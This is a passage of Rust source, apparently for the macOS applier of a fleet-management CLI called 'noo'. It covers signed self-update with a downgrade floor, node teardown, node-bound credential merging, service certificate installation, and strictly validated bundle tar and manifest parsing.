    let payload = match std::fs::read(files.join("cli-binary")) {
        Ok(b) if !b.is_empty() => b,
        _ => return Ok(None),
    };
    let want = manifest
        .lines()
        .filter_map(|l| {
            let mut it = l.split_whitespace();
            match (it.next(), it.next()) {
                (Some(sum), Some("cli-binary")) => Some(sum.to_string()),
                _ => None,
            }
        })
        .next();
    let have = { use sha2::{Digest, Sha256}; hex::encode(Sha256::digest(&payload)) };
    match want {
        Some(w) if w == have => {}
        Some(_) => return Err("cli-binary payload does not match the signed manifest — refusing (74)".into()),
        None => return Ok(None),
    }
    let running = std::env::current_exe()
        .ok()
        .and_then(|p| std::fs::read(p).ok())
        .map(|b| { use sha2::{Digest, Sha256}; hex::encode(Sha256::digest(&b)) });
    if running.as_deref() == Some(have.as_str()) {
        // Already this binary: the kind really is unknown to the newest CLI
        // the controller has, which is a genuine refusal, not a stale one.
        return Ok(None);
    }
    // The downgrade floor BEFORE anything is written (second review, M2):
    // this path runs ahead of verify_bundle's own floor check.
    let got = apply_generation_of(&payload);
    if got < APPLY_GENERATION {
        return Err(format!(
            "REFUSED — the bundle's CLI is applier generation {got}, older than this one \
             ({APPLY_GENERATION}); installing it would re-open retired lanes (65)"
        ));
    }
    // i908: the CLI is this Mac's applier and runs as root, so it replaces
    // itself only if the RELEASE listed it (`crate::release_gate`), and never
    // with an older release than the floor or than itself.
    let mut gated: Payloads = std::collections::BTreeMap::new();
    gated.insert("cli-binary".to_string(), payload.clone());
    for k in ["release-sums", "release-sums.sig", "release-version"] {
        if let Ok(b) = std::fs::read(files.join(k)) {
            gated.insert(k.to_string(), b);
        }
    }
    let floor = std::fs::read_to_string(Path::new(ROOT_ANCHOR_DIR).join(crate::release_gate::FLOOR_FILE)).ok();
    crate::release_gate::darwin_check(&gated, "", floor.as_deref(), env!("CARGO_PKG_VERSION"), crate::release_sig::RELEASE_PUBKEYS_HEX)?;
    root_install(&payload, Path::new("/usr/local/bin/noo"), 0o755).map_err(|e| format!("cli-binary: {e}"))?;
    crate::ui::done("noo node fetch: CLI updated from the bundle — re-running this apply under it");
    Ok(Some(REEXEC.to_string()))
}

/// Where this node records its release floor (i908): root's anchor directory
/// under launchd, the user's pki on an unprivileged run.
fn release_floor_path(base: &Path, as_root: bool) -> PathBuf {
    let dir = if as_root { PathBuf::from(ROOT_ANCHOR_DIR) } else { base.join("pki") };
    dir.join(crate::release_gate::FLOOR_FILE)
}

/// ` release-check: generation=<n> release=<floor|none>` for the apply report:
/// what `noo cluster verify`'s `release check` row reads (the Linux applier
/// prints the same line).
fn release_check_note(base: &Path, as_root: bool) -> String {
    let floor = std::fs::read_to_string(release_floor_path(base, as_root)).ok();
    let field = |k: &str| floor.as_deref().and_then(|t| crate::release_gate::floor_field(t, k)).unwrap_or("none").to_string();
    format!(" release-check: generation={APPLY_GENERATION} release={} release-prev={}", field("release-final"), field("release-prev"))
}

/// Sentinel error: the bundle replaced the daemon's CLI; re-run under it.
const REEXEC: &str = "__reexec__";
/// Sentinel from `darwin_apply`: the bundle was a signed teardown and the
/// dismantle ran — the poller reports, then boots ITSELF out.
const TEARDOWN: &str = "__teardown__";

/// `NOO_DATA_ROOT` from the agent env the rail installed (falls back to the
/// pre-rename key). None when the file or key is absent — then there is no
/// data root to purge.
fn data_root_from_env(env_path: &Path) -> Option<String> {
    let txt = std::fs::read_to_string(env_path).ok()?;
    txt.lines()
        .filter_map(|l| l.strip_prefix("NOO_DATA_ROOT=").or_else(|| l.strip_prefix("PAI_DATA_ROOT=")))
        .map(super::env_quote::env_unquote)
        .find(|v| !v.is_empty())
}

/// Return this Mac to never-met-the-fleet: stop and unload the agent
/// daemon, drop the identity tree (pki, birth key, agent env, binary),
/// purge the data root when asked, and log the box out of the tailnet
/// (package kept — the Mac lane never installs tailscale, so it never
/// uninstalls it). The FETCH daemon is booted out by the caller, detached,
/// after the apply report has gone: launchd has no oneshot cgroup to lose
/// the child to (the linux #83 failure), a plain detached `sh` survives.
fn darwin_dismantle(base: &Path, as_root: bool, purge_data: bool) {
    let launchctl = |args: &[&str]| -> (i32, String) {
        let mut cmd = Command::new(if as_root { LAUNCHCTL } else { SUDO });
        if !as_root { cmd.arg(LAUNCHCTL); }
        run(cmd.args(args))
    };
    let _ = launchctl(&["bootout", &format!("system/{AGENT_LABEL}")]);
    // Root paths with root resumed; the user's tree (the data root named in
    // the user-writable agent.env, and ~/noomesh) as the user, so a path the
    // user wrote there can never make root delete something else (H2).
    let root_guard = privs::root();
    let _ = std::fs::remove_file(format!("/Library/LaunchDaemons/{AGENT_LABEL}.plist"));
    // The harness and the helper are system daemons too; a teardown that
    // left either bootstrapped would leave root processes on a node that
    // no longer belongs to the fleet.
    let _ = launchctl(&["bootout", &format!("system/{HARNESS_LABEL}")]);
    let _ = std::fs::remove_file(format!("/Library/LaunchDaemons/{HARNESS_LABEL}.plist"));
    let _ = launchctl(&["bootout", "system/net.noomesh.hostd"]);
    let _ = std::fs::remove_file("/Library/LaunchDaemons/net.noomesh.hostd.plist");
    if as_root {
        let _ = std::fs::remove_file(HOSTD_BIN);
        // The root-owned trust anchors: a de-enrolled node
        // trusts nothing of this fleet's.
        let _ = std::fs::remove_dir_all(ROOT_ANCHOR_DIR);
        let _ = std::fs::remove_dir_all(ROOT_STATE_DIR);
    }
    drop(root_guard);
    if purge_data {
        if let Some(root) = data_root_from_env(&base.join("agent.env")) {
            // Never a bare "/" and never a relative path, whatever the env says.
            if root.starts_with('/') && root.trim_end_matches('/').len() > 1 {
                let _ = std::fs::remove_dir_all(&root);
            }
        }
    }
    let ts = ["/usr/local/bin/tailscale", "/opt/homebrew/bin/tailscale",
              "/Applications/Tailscale.app/Contents/MacOS/Tailscale"]
        .into_iter().find(|p| Path::new(p).is_file());
    if let Some(ts) = ts {
        // Root runs it only from a root-owned path; anywhere else (Homebrew's
        // prefix is the user's on Apple Silicon) it runs AS THE USER, who
        // could have replaced it (H2 third review).
        let trusted = { let _r = privs::root(); root_exec_trustworthy(Path::new(ts)).is_ok() };
        let (rc, out) = if trusted {
            run(Command::new(ts).arg("logout"))
        } else {
            output_text(lowered_output(Command::new(ts).arg("logout")))
        };
        let who = if trusted { "root" } else { "user" };
        let detail = if rc == 0 {
            format!("tailscale logout rc 0 (as {who})")
        } else {
            crate::ui::warned(&format!("noo node fetch: `{ts} logout` failed (rc {rc}): {out}"));
            format!("tailscale logout rc {rc} (as {who}) — this Mac may still be on the tailnet")
        };
        if let Ok(mut g) = TEARDOWN_DETAIL.lock() {
            *g = Some(detail);
        }
    } else if let Ok(mut g) = TEARDOWN_DETAIL.lock() {
        *g = Some("no tailscale CLI found — tailnet logout not attempted".into());
    }
    let _ = std::fs::remove_dir_all(base);
}

/// The fleet-wide credentials, merged into the Mac's `agent.env`. (Two since
/// An earlier release retired the shared `NATS_USER`/`NATS_PASSWORD` pair; a node's
/// bus credential rides the `nats-creds` kind instead.)
///
/// Mirrors the `fleet-secrets` block in `noo-apply.sh` line for line,
/// including the refusals — the two are one contract, and a Mac that
/// accepted a payload Linux refuses would be the gap worth having.
pub(crate) const FLEET_SECRET_KEYS: &[&str] =
    &["NOO_CLUSTER_SECRET", "NOO_NODE_AGENT_TOKEN"];

/// Merge the `NATS_NODE_USER` / `NATS_NODE_PASSWORD` lines of a nats-creds
/// payload into the agent env: existing lines for those two keys are
/// replaced, everything else is kept byte-for-byte. Only those two keys are
/// taken from the payload — anything else in it is ignored, not installed.
fn merge_nats_creds(payload: &str, env_path: &Path, me: &str) -> Result<(), String> {
    let mut user = String::new();
    let mut pass = String::new();
    let mut node = String::new();
    for line in payload.lines() {
        let t = line.trim();
        if let Some(v) = t.strip_prefix("NODE=") { node = v.trim().to_string(); }
        if let Some(v) = t.strip_prefix("NATS_NODE_USER=") { user = v.trim().to_string(); }
        if let Some(v) = t.strip_prefix("NATS_NODE_PASSWORD=") { pass = v.trim().to_string(); }
    }
    // Bound to this node, like the Linux applier (second review, L4): a
    // credential built for another node must not land here.
    if node.is_empty() {
        return Err("nats-creds has no NODE= line — refusing an unbound payload".into());
    }
    if !me.is_empty() && node != me {
        return Err(format!("nats-creds names '{node}' but this node is '{me}' — refusing"));
    }
    if user.is_empty() || pass.is_empty() {
        return Err("nats-creds lacks NATS_NODE_USER / NATS_NODE_PASSWORD".into());
    }
    let existing = std::fs::read_to_string(env_path).map_err(|e| format!("read {}: {e}", env_path.display()))?;
    let mut out: Vec<String> = existing
        .lines()
        .filter(|l| !l.starts_with("NATS_NODE_USER=") && !l.starts_with("NATS_NODE_PASSWORD="))
        .map(str::to_string)
        .collect();
    out.push(format!("NATS_NODE_USER={}", super::env_quote::env_quote(&user)));
    out.push(format!("NATS_NODE_PASSWORD={}", super::env_quote::env_quote(&pass)));
    std::fs::write(env_path, out.join("\n") + "\n").map_err(|e| format!("write {}: {e}", env_path.display()))?;
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(env_path, std::fs::Permissions::from_mode(0o600));
    Ok(())
}

fn merge_fleet_secrets(body: &str, env_path: &Path, me: &str) -> Result<(), String> {
    let mut carried: Vec<(String, String)> = Vec::new();
    let mut node = String::new();
    for line in body.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let Some((k, v)) = t.split_once('=') else {
            return Err(format!("fleet-secrets: '{t}' is not KEY=value — refusing"));
        };
        if k == "NODE" {
            node = v.trim().to_string();
            continue;
        }
        if !FLEET_SECRET_KEYS.contains(&k) {
            return Err(format!("fleet-secrets: '{k}' is not a fleet key — refusing"));
        }
        if v.is_empty() {
            return Err(format!("fleet-secrets: '{k}' has no value — refusing"));
        }
        carried.push((k.to_string(), v.to_string()));
    }
    if node.is_empty() {
        return Err("fleet-secrets: no NODE= line — refusing an unbound payload".into());
    }
    // Same anti-replay check the applier makes: a payload built for another
    // node must not land here just because it decrypted.
    if !me.is_empty() && node != me {
        return Err(format!("fleet-secrets names '{node}' but this node is '{me}' — refusing"));
    }
    if carried.is_empty() {
        return Err("fleet-secrets: names no fleet key — nothing to converge".into());
    }
    let existing = std::fs::read_to_string(env_path)
        .map_err(|e| format!("{}: {e} — provision this node before converging its credentials", env_path.display()))?;
    let mut out = String::with_capacity(existing.len());
    // Drop only the keys this payload carries: a payload naming one key
    // must not blank the other.
    for line in existing.lines() {
        let keep = match line.split_once('=') {
            Some((k, _)) => !carried.iter().any(|(ck, _)| ck == k),
            None => true,
        };
        if keep {
            out.push_str(line);
            out.push('\n');
        }
    }
    for (k, v) in &carried {
        out.push_str(&format!("{k}={}\n", super::env_quote::env_quote(v)));
    }
    if !out.lines().any(|l| l.starts_with("NODE_ID=") && l.len() > "NODE_ID=".len()) {
        return Err("fleet-secrets: merge lost NODE_ID — aborting".into());
    }
    let tmp = env_path.with_extension("next");
    std::fs::write(&tmp, &out).map_err(|e| e.to_string())?;
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o600));
    }
    std::fs::rename(&tmp, env_path).map_err(|e| e.to_string())
}

/// Install the `svc-<x>.crt` / `svc-<x>.key` pairs a bundle carries into
/// `<pki>/services/<x>/service.{crt,key}` — the macOS half of noo-apply's
/// block for the same kinds. Cert 0644, key 0600, directory 0755, each file
/// written beside its target and renamed over it. Refuses a half pair. A
/// leaf the bundle does not carry is left alone (revocation is its own
/// verb). Runs as the user (the agent and Docker Desktop read these as that
/// user), from the verified payloads. Returns the services installed.
pub(crate) fn install_service_leaves(payloads: &Payloads, pki: &Path) -> Result<Vec<&'static str>, String> {
    use std::os::unix::fs::PermissionsExt;
    let mut done = Vec::new();
    for l in crate::commands::node_leaves::NODE_DOOR_LEAVES {
        let (c, k) = match (payloads.get(l.crt_kind), payloads.get(l.key_kind)) {
            (None, None) => continue,
            (Some(c), Some(k)) => (c, k),
            _ => return Err(format!("svc-{} carries half a leaf (cert and key travel together) — refusing", l.service)),
        };
        let dir = pki.join("services").join(l.service);
        std::fs::create_dir_all(&dir).map_err(|e| format!("mkdir {}: {e}", dir.display()))?;
        for d in [pki.join("services"), dir.clone()] {
            std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755))
                .map_err(|e| format!("chmod {}: {e}", d.display()))?;
        }
        for (bytes, name, mode) in [(k, "service.key", 0o600), (c, "service.crt", 0o644)] {
            user_write(&dir.join(name), bytes, mode).map_err(|e| format!("install {name}: {e}"))?;
        }
        done.push(l.service);
    }
    Ok(done)
}

/// Install the `svc-addon-<name>.crt` / `.key` pairs a bundle carries into
/// `<pki>/services/addon-<name>/service.{crt,key}` — the add-on workload door
/// leaves, same modes and temp + rename as [`install_service_leaves`]. Every
/// name is re-judged by `node_leaves::addon_leaf_kind_ok` (nothing malformed
/// reaches a path join); a half pair is refused; a leaf the bundle omits is
/// left alone. Returns the service names installed.
pub(crate) fn install_addon_leaves(payloads: &Payloads, pki: &Path) -> Result<Vec<String>, String> {
    use std::os::unix::fs::PermissionsExt;
    let mut stems = std::collections::BTreeSet::new();
    for kind in payloads.keys() {
        if !kind.starts_with("svc-addon-") {
            continue;
        }
        if !crate::commands::node_leaves::addon_leaf_kind_ok(kind) {
            return Err(format!("'{kind}' is not a well-formed add-on leaf kind — refusing"));
        }
        let stem = kind.trim_end_matches(".crt").trim_end_matches(".key");
        stems.insert(stem.trim_start_matches("svc-").to_string());
    }
    let mut done = Vec::new();
    for service in stems {
        let (c, k) = match (payloads.get(&format!("svc-{service}.crt")), payloads.get(&format!("svc-{service}.key"))) {
            (Some(c), Some(k)) => (c, k),
            _ => return Err(format!("svc-{service} carries half a leaf (cert and key travel together) — refusing")),
        };
        let dir = pki.join("services").join(&service);
        std::fs::create_dir_all(&dir).map_err(|e| format!("mkdir {}: {e}", dir.display()))?;
        for d in [pki.join("services"), dir.clone()] {
            std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755))
                .map_err(|e| format!("chmod {}: {e}", d.display()))?;
        }
        for (bytes, name, mode) in [(k, "service.key", 0o600), (c, "service.crt", 0o644)] {
            user_write(&dir.join(name), bytes, mode).map_err(|e| format!("install {name}: {e}"))?;
        }
        done.push(service);
    }
    Ok(done)
}

/// The `host-telemetry` payload is bound to one node and carries nothing
/// else: exactly one non-blank line, `NODE=<name>`. A fixed operation, so no
/// command, path or value can ride in it. Mirrors `host_telemetry_payload_ok`
/// in noo-apply.sh (65 anything else, 76 another node).
pub(crate) fn host_telemetry_binding(body: &str, me: &str) -> Result<(), String> {
    let lines: Vec<&str> = body.lines().filter(|l| !l.trim().is_empty()).collect();
    let name = match lines.as_slice() {
        [one] => one.strip_prefix("NODE=").filter(|n| !n.is_empty()
            && n.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))),
        _ => None,
    };
    let Some(want) = name else {
        return Err("host-telemetry carries nothing but NODE=<name> - refusing a payload with anything else".into());
    };
    if want != me {
        return Err(format!("host-telemetry names '{want}' but this node is '{me}' - refusing"));
    }
    Ok(())
}

/// Mac half of the `host-telemetry` kind: the brew tailscaled's plist key
/// (unless the operator's opt-in marker exists), a launchctl restart only when
/// the key was added, and `brew analytics off` as the console user.
fn host_telemetry_darwin(user: &str, as_root: bool) -> Result<(), String> {
    use crate::vendor::{tailscale_brew_plist, tailscale_nologs_mac_steps, TAILSCALE_NO_LOGS_ENV, TAILSCALE_UPLOAD_MARKER};
    let plist = tailscale_brew_plist();
    // Absolute paths only (H2 third review): the steps name launchctl bare.
    let abs = |a: &str| if a == "launchctl" { LAUNCHCTL.to_string() } else { a.to_string() };
    let sudo = |argv: &[String]| -> Command {
        let mut c = Command::new(if as_root { abs(&argv[0]) } else { SUDO.to_string() });
        if as_root {
            c.args(&argv[1..]);
        } else {
            c.arg(abs(&argv[0])).args(&argv[1..]);
        }
        c
    };
    let marker = Path::new(TAILSCALE_UPLOAD_MARKER).exists();
    if marker {
        crate::ui::done(&format!("host-telemetry: skipped - operator opt-in ({TAILSCALE_UPLOAD_MARKER} exists)"));
    } else if !Path::new(plist).is_file() {
        crate::ui::done("host-telemetry: no brew tailscale service here (the Standalone and App Store apps cannot be switched)");
    } else {
        let (_, printed) = run(Command::new("/usr/libexec/PlistBuddy")
            .args(["-c", &format!("Print :EnvironmentVariables:{TAILSCALE_NO_LOGS_ENV}"), plist]));
        let steps = tailscale_nologs_mac_steps(plist, printed.trim() == "true", false);
        if steps.is_empty() {
            crate::ui::done("host-telemetry: tailscaled's log upload is already off (no change, not restarted)");
        }
        for (argv, may_fail) in &steps {
            let (rc, out) = run(&mut sudo(argv));
            if rc != 0 && !may_fail {
                return Err(format!("host-telemetry: `{}` failed: {out}", argv.join(" ")));
            }
        }
        if !steps.is_empty() {
            std::thread::sleep(std::time::Duration::from_secs(3));
            crate::ui::done("host-telemetry: tailscaled client log upload off (restarted)");
        }
    }
    // Homebrew refuses to run as root: ask it as the console user. Best effort.
    for brew in ["/opt/homebrew/bin/brew", "/usr/local/bin/brew"] {
        if Path::new(brew).is_file() {
            let mut c = if as_root { let mut c = Command::new(SUDO); c.args(["-u", user, ENV]); c } else { Command::new(ENV) };
            let _ = run(c.args(["HOMEBREW_NO_ANALYTICS=1", brew, "analytics", "off"]));
            break;
        }
    }
    Ok(())
}

/// The generation of this CLI as an applier. A bundle's
/// `cli-binary` must carry a generation at least this high: an older CLI has
/// the CA-signed lane open by default (1), or installs root code without the
/// release check (2, i908: `crate::release_gate`). `#[used]` keeps the marker
/// in every build, which is what the next CLI's floor check reads.
const APPLY_GENERATION: u32 = 2;
#[used]
static APPLY_GENERATION_MARKER: [u8; 24] = *b"noo-apply-generation=02;";

/// The highest `noo-apply-generation=NN;` marker in a CLI binary, 0 if none.
fn apply_generation_of(bin: &[u8]) -> u32 {
    const NEEDLE: &[u8] = b"noo-apply-generation=";
    let mut best = 0;
    let mut i = 0;
    while let Some(at) = bin[i..].windows(NEEDLE.len()).position(|w| w == NEEDLE) {
        let start = i + at + NEEDLE.len();
        let digits: Vec<u8> = bin[start..].iter().take(4).take_while(|c| c.is_ascii_digit()).copied().collect();
        if !digits.is_empty() && bin.get(start + digits.len()) == Some(&b';') {
            if let Ok(n) = std::str::from_utf8(&digits).unwrap_or("0").parse::<u32>() {
                best = best.max(n);
            }
        }
        i = start;
    }
    best
}

/// The kinds a manifest's payload lines name, in order.
fn manifest_kinds(manifest: &str) -> Vec<String> {
    manifest
        .lines()
        .filter(|l| !l.starts_with('#'))
        .filter_map(|l| l.split_whitespace().nth(1).map(str::to_string))
        .collect()
}

/// Text kinds: no CR, no NUL (see `noo-apply.sh` TEXT_KINDS).
const TEXT_KINDS: &[&str] = &[
    "agent-env", "harness-env", "nats-creds", "fleet-secrets", "host-telemetry", "teardown",
    "cli-user", "signing-pub", "ca.crt", "node.crt", "node.key", "agent-plist", "run-agent",
    "harness-plist", "run-harness", "restart-backends", "vendor-cli-manifest",
    "vendor-cli-2-manifest", "vendor-cli-3-manifest", "netns-unit",
];

/// Where a ROOT apply keeps its trust anchors (`ca.crt`, `signing.pub`):
/// root:wheel, outside the user's ~/noomesh, which every apply chowns to
/// the user.
const ROOT_ANCHOR_DIR: &str = "/Library/Application Support/noomesh/pki";

/// The root anchor dir, created on first use from the user's copy (the
/// one-time migration for a Mac enrolled before the move; the same trust the
/// node already had, taken once, and never again from a user-owned file).
/// The user's copy arrives as bytes the caller read AS THE USER.
fn ensure_root_anchors(user: &UserAnchors, root: &Path) -> Result<PathBuf, String> {
    let _r = privs::root();
    ensure_root_anchors_with(user, root, privs::is_root_process())
}

fn ensure_root_anchors_with(user: &UserAnchors, root: &Path, check_owner: bool) -> Result<PathBuf, String> {
    use std::os::unix::fs::PermissionsExt;
    // Second review, L1: a pre-existing anchor dir (or its parent) that is a
    // symlink, not root's, or writable by others is refused — whoever owns
    // it would own the trust decision.
    if check_owner {
        if let Some(parent) = root.parent() {
            root_dir_trustworthy(parent)?;
        }
        root_dir_trustworthy(root)?;
    }
    if !root.join("ca.crt").is_file() {
        let Some(ca) = &user.ca else {
            return Err(format!("no CA trust anchor at {} or ~/noomesh/pki — re-run `noo enroll` (77)", root.display()));
        };
        // The enroll-time pin is REQUIRED (H2 third review, L5): the CA taken
        // from the user's copy must be the CA the enrollment blob pinned, and
        // a deleted pin must not turn the check off.
        let Some(pin) = user.pin.as_deref().filter(|p| !p.is_empty()) else {
            return Err("REFUSED — ~/noomesh/ca.sha256 (the CA pin recorded at enroll) is missing, so the CA in \
                        ~/noomesh/pki cannot be taken as this Mac's root trust anchor; re-run `noo enroll` (77)".into());
        };
        let have = cert_der_sha256(ca).unwrap_or_default();
        if !have.eq_ignore_ascii_case(pin) {
            return Err(format!(
                "REFUSED — ~/noomesh/pki/ca.crt (sha256 {have}) is not the CA this Mac enrolled with ({pin}); \
                 re-run `noo enroll` (77)"));
        }
        if let Some(parent) = root.parent() {
            std::fs::create_dir_all(parent).map_err(|e| format!("anchor dir {}: {e}", parent.display()))?;
            let _ = std::fs::set_permissions(parent, std::fs::Permissions::from_mode(0o755));
        }
        std::fs::create_dir_all(root).map_err(|e| format!("anchor dir {}: {e}", root.display()))?;
        let _ = std::fs::set_permissions(root, std::fs::Permissions::from_mode(0o755));
        if check_owner {
            // Created by root just now; re-checked before a byte lands in it.
            if let Some(parent) = root.parent() {
                root_dir_trustworthy(parent)?;
            }
            root_dir_trustworthy(root)?;
        }
        let chown = check_owner && unsafe { libc::geteuid() } == 0;
        if let Some(sp) = &user.signing {
            write_new_file(&root.join("signing.pub"), sp, 0o644, chown).map_err(|e| format!("anchor signing.pub: {e}"))?;
        }
        write_new_file(&root.join("ca.crt"), ca, 0o644, chown).map_err(|e| format!("anchor ca.crt: {e}"))?;
        crate::ui::note(&format!(
            "trust anchors moved to {} (root-owned); ~/noomesh/pki is no longer trusted for bundles",
            root.display()));
    }
    let _ = std::fs::set_permissions(root, std::fs::Permissions::from_mode(0o755));
    if check_owner && unsafe { libc::geteuid() } == 0 {
        // Inside a directory just shown to be root's alone: nothing here can
        // be a planted link, and lchown would not follow one anyway.
        for p in [root.to_path_buf(), root.join("ca.crt"), root.join("signing.pub")] {
            let _ = std::os::unix::fs::lchown(&p, Some(0), Some(0));
        }
    }
    for name in ["ca.crt", "signing.pub"] {
        let _ = std::fs::set_permissions(root.join(name), std::fs::Permissions::from_mode(0o644));
    }
    Ok(root.to_path_buf())
}

/// A fresh 0700 directory for root's stage: under ROOT_STATE_DIR (root's
/// own, checked with its parent) when this process is root, never the
/// shared temp dir (H2 third review, L7). An unprivileged run stages in its
/// own temp dir, where it can harm nobody but itself.
fn private_stage_dir(prefix: &str) -> Result<PathBuf, String> {
    let under = if privs::is_root_process() {
        ensure_root_state_dir(Path::new(ROOT_STATE_DIR))?;
        PathBuf::from(ROOT_STATE_DIR)
    } else {
        std::env::temp_dir()
    };
    private_stage_dir_in(&under, prefix)
}

/// A fresh 0700 directory in `under`, never one that already existed (a
/// predictable name is a race another user can win).
fn private_stage_dir_in(under: &Path, prefix: &str) -> Result<PathBuf, String> {
    use std::os::unix::fs::DirBuilderExt;
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir = under.join(format!("{prefix}-{}-{nanos:x}", std::process::id()));
    std::fs::DirBuilder::new()
        .mode(0o700)
        .create(&dir)
        .map_err(|e| format!("stage {}: {e}", dir.display()))?;
    Ok(dir)
}

/// Extract a bundle tar into `stage`, writing ONLY regular files named
/// `manifest`, `manifest.sig`, `manifest.xsig.N` or `files/<kind>` (and the
/// `files` directory). Any other member — symlink, hardlink, device, a long
/// name or pax header, a path outside that layout, a duplicate — refuses the
/// whole bundle before anything is written. Parity with `noo-apply.sh`
/// `bundle_tar_ok`.
pub(crate) fn extract_bundle(tar: &[u8], stage: &Path) -> Result<(), String> {
    let members = tar_members(tar)?;
    let mut seen = std::collections::HashSet::new();
    for (name, kind, _, _) in &members {
        let n = name.trim_end_matches('/');
        if !seen.insert(n.to_string()) {
            return Err(format!("REFUSED — the bundle carries '{n}' twice (65)"));
        }
        let ok = match *kind {
            b'0' | 0 => bundle_member_name_ok(n),
            b'5' => n == "files",
            _ => false,
        };
        if !ok {
            let what = if matches!(*kind, b'0' | 0 | b'5') { "not one a bundle may carry".to_string() }
                       else { format!("type '{}': not a regular file", *kind as char) };
            return Err(format!("REFUSED — bundle member '{n}' is {what} (65)"));
        }
    }
    std::fs::create_dir_all(stage.join("files")).map_err(|e| format!("stage: {e}"))?;
    for (name, kind, off, len) in members {
        if kind == b'5' {
            continue;
        }
        let dst = stage.join(name.trim_end_matches('/'));
        let mut f = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&dst)
            .map_err(|e| format!("stage {}: {e}", dst.display()))?;
        std::io::Write::write_all(&mut f, &tar[off..off + len]).map_err(|e| format!("stage: {e}"))?;
    }
    Ok(())
}

fn bundle_member_name_ok(n: &str) -> bool {
    if matches!(n, "manifest" | "manifest.sig") {
        return true;
    }
    if let Some(d) = n.strip_prefix("manifest.xsig.") {
        return !d.is_empty() && d.len() <= 2 && d.bytes().all(|c| c.is_ascii_digit());
    }
    if let Some(k) = n.strip_prefix("files/") {
        return !k.is_empty()
            && !k.starts_with('.')
            && k.bytes().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'.' || c == b'-');
    }
    false
}

/// `(name, typeflag, data offset, size)` for each member of a ustar/GNU tar.
fn tar_members(tar: &[u8]) -> Result<Vec<(String, u8, usize, usize)>, String> {
    let bad = |why: &str| Err(format!("REFUSED — the bundle is not a well-formed tar ({why}) (65)"));
    let mut out = Vec::new();
    let mut at = 0;
    while at + 512 <= tar.len() {
        let h = &tar[at..at + 512];
        if h.iter().all(|b| *b == 0) {
            return Ok(out);
        }
        let field = |a: usize, b: usize| -> &[u8] {
            let f = &h[a..b];
            &f[..f.iter().position(|c| *c == 0).unwrap_or(f.len())]
        };
        let Ok(name) = std::str::from_utf8(field(0, 100)) else { return bad("a name that is not UTF-8") };
        let prefix = if &h[257..262] == b"ustar" { std::str::from_utf8(field(345, 500)).unwrap_or("") } else { "" };
        if !prefix.is_empty() {
            return bad("a prefixed name");
        }
        let size_s = std::str::from_utf8(field(124, 136)).unwrap_or("").trim();
        let Ok(size) = usize::from_str_radix(if size_s.is_empty() { "0" } else { size_s }, 8) else {
            return bad("a size that does not parse");
        };
        let data = at + 512;
        if data + size > tar.len() {
            return bad("a member that runs past the end");
        }
        out.push((name.to_string(), h[156], data, size));
        at = data + size.div_ceil(512) * 512;
    }
    bad("no end-of-archive marker")
}

/// Where the root fetch daemon logs: a root-owned directory, not /tmp
/// (second review, L4 — a world-writable /tmp path is a symlink target).
pub(crate) const FETCH_LOG: &str = "/Library/Logs/noomesh-fetch.log";

/// One manifest shape for every reader (parity with `noo-apply.sh`
/// `manifest_ok`): header lines exactly as built, payload lines exactly
/// `<64 hex><two spaces><kind>`, anchored at column 1, nothing else.
fn manifest_shape_ok(m: &[u8]) -> Result<(), String> {
    let bad = || Err("REFUSED — the manifest has a line that is not a header or '<sha256>  <kind>' (65)".to_string());
    if m.contains(&b'\r') || m.contains(&0) {
        return bad();
    }
    let Ok(text) = std::str::from_utf8(m) else { return bad() };
    let name_ok = |v: &str, max: usize, extra: &[u8]| {
        !v.is_empty() && v.len() <= max && v.bytes().all(|c| c.is_ascii_alphanumeric() || extra.contains(&c))
    };
    for line in text.lines() {
        let ok = if line == "#noo-bundle 2" {
            true
        } else if let Some(n) = line.strip_prefix("#node ") {
            name_ok(n, 64, b"._-")
        } else if let Some(t) = line.strip_prefix("#issued ") {
            !t.is_empty() && t.len() <= 12 && t.bytes().all(|c| c.is_ascii_digit())
        } else if line.len() > 66 && &line[64..66] == "  " {
            let (sum, kind) = (&line[..64], &line[66..]);
            sum.bytes().all(|c| c.is_ascii_digit() || (b'a'..=b'f').contains(&c))
                && kind.len() <= 64
                && kind.bytes().next().is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
                && kind.bytes().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'.' || c == b'-')
        } else {
            false
        };
        if !ok {
            return bad();
        }
    }
    Ok(())
}

/// What the last verified bundle came in on, and which anchors it was judged
/// against, for the apply report: `verified-by: <lane> ca-lane: retired
/// anchors: ca sha256:<DER> signing sha256:<SPKI PEM>` — the same words the
/// Linux applier reports, plus the Mac's anchor fingerprints, which
/// `noo cluster verify` compares with the controller's.
static LAST_VERIFIED: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

fn record_verified(via: &str, ca: &Path, signing_pub: &Path) {
    let ca_fp = std::fs::read(ca).ok().and_then(|p| cert_der_sha256(&p).ok()).unwrap_or_else(|| "-".into());
    let sp_fp = std::fs::read(signing_pub)
        .map(|p| crate::commands::security_local::signing_pub_fingerprint(&p))
        .unwrap_or_else(|_| "-".into());
    if let Ok(mut g) = LAST_VERIFIED.lock() {
        *g = Some(format!("verified-by: {via} ca-lane: retired anchors: ca sha256:{ca_fp} signing sha256:{sp_fp}"));
    }
}

fn last_verified() -> String {
    LAST_VERIFIED.lock().ok().and_then(|g| g.clone()).unwrap_or_default()
}

/// Root binaries this apply was refused (H2 third review, verification
/// item 1): `root_install` will not write into a directory that is not
/// root's alone (a Homebrew-owned /usr/local/bin), and the rest of the apply
/// still lands — so the refusal must reach the controller in the report, or
/// "applied, rc 0" hides a node still running its old CLI or helper.
static ROOT_REFUSED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

fn note_root_refused(what: &str) {
    if let Ok(mut g) = ROOT_REFUSED.lock() {
        if !g.iter().any(|w| w == what) {
            g.push(what.to_string());
        }
    }
}

fn root_refused() -> Vec<String> {
